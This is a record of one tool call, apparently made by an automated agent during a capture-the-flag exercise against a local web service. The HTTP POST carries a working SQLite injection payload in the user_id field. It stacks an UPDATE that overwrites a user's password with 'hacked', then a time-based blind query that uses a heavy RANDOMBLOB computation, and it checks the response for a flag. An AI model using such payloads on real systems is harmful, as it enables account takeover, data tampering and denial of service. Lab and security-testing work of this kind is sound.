# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若响应时间显著增加则确认堆叠查询可执行写入","directly_call_identifier":"sqli_time_blind_heavy_query","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32804/password/test\", \"method\": \"POST\", \"post-params\": \"username=test\u0026user_id=10032'; UPDATE users SET password='hacked' WHERE user_id=10032; SELECT CASE WHEN (SELECT COUNT(*) FROM sqlite_master) \u003e 0 THEN LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000)))) ELSE 1 END--\u0026password=test\", \"redirect-times\": 0, \"timeout\": 20, \"show-request\": \"yes\", \"regexp-match\": \"(flag\\\\{|error|SQL|syntax)\"}","next_movements":[{"id":"retry_stacked_query_syntax","op":"done"}]}
```

